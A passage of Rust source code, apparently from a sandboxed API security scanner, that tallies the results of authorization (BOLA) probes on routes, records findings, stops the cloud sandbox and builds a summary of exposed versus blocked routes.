                    evidence_refs: Vec::new(),
                    retest: None,
                };
                append_trajectory(
                    &canonical_root,
                    "sandbox_exploit_verified",
                    &finding,
                    cross_status,
                    owner_status,
                    None,
                )?;
                probes.push(RouteProbeSummary {
                    method: candidate.method.clone(),
                    path: candidate.probe_path.clone(),
                    source: candidate.source.clone(),
                    line: candidate.line,
                    cross_user_status: cross_status,
                    owner_status,
                    verdict: "exposed",
                    oracle: "bola",
                });
                findings.push(finding);
            } else {
                let _ = owner_raw;
                probes.push(RouteProbeSummary {
                    method: candidate.method.clone(),
                    path: candidate.probe_path.clone(),
                    source: candidate.source.clone(),
                    line: candidate.line,
                    cross_user_status: cross_status,
                    owner_status,
                    verdict: if matches!(cross_status, Some(401 | 403 | 404)) && owner_status == Some(200) {
                        "blocked"
                    } else {
                        "not_reproduced"
                    },
                    oracle: "bola",
                });
            }
        }
        Ok(())
    })();

    // Always stop the cloud sandbox so per-second metering halts cleanly.
    if let Err(stop_err) = stop_sandbox(credentials, &sbx.id) {
        eprintln!("august: warning: could not stop sandbox {}: {stop_err:#}", sbx.id);
    }
    probe_run?;

    let mut primary_finding_path = None;
    let mut findings_list_path = None;
    if let Some(first) = findings.first() {
        primary_finding_path = Some(save_finding(&canonical_root, first)?);
        findings_list_path = Some(save_findings_list(&canonical_root, &findings)?);
    }

    let exposed_count = findings.len();
    let probed_count = probes.len();
    Ok(AttackOutcome {
        exposed: exposed_count > 0,
        routes_discovered: candidates.len(),
        routes_probed: probed_count,
        exposed_count,
        primary_finding_path,
        findings_list_path,
        model_note: Some(format!("Executed inside scope-locked August Sandbox {}", sbx.id)),
        probes,
        findings,
        summary: if exposed_count > 0 {
            format!(
                "Confirmed {} exposure(s) on {} via Sandbox {}",
                exposed_count, domain, sbx.id
            )
        } else {
            format!(
                "All {} route(s) blocked unauthorized access on {} (Sandbox {})",
                probed_count,
                domain,
                sbx.id
            )
        },
    })
}
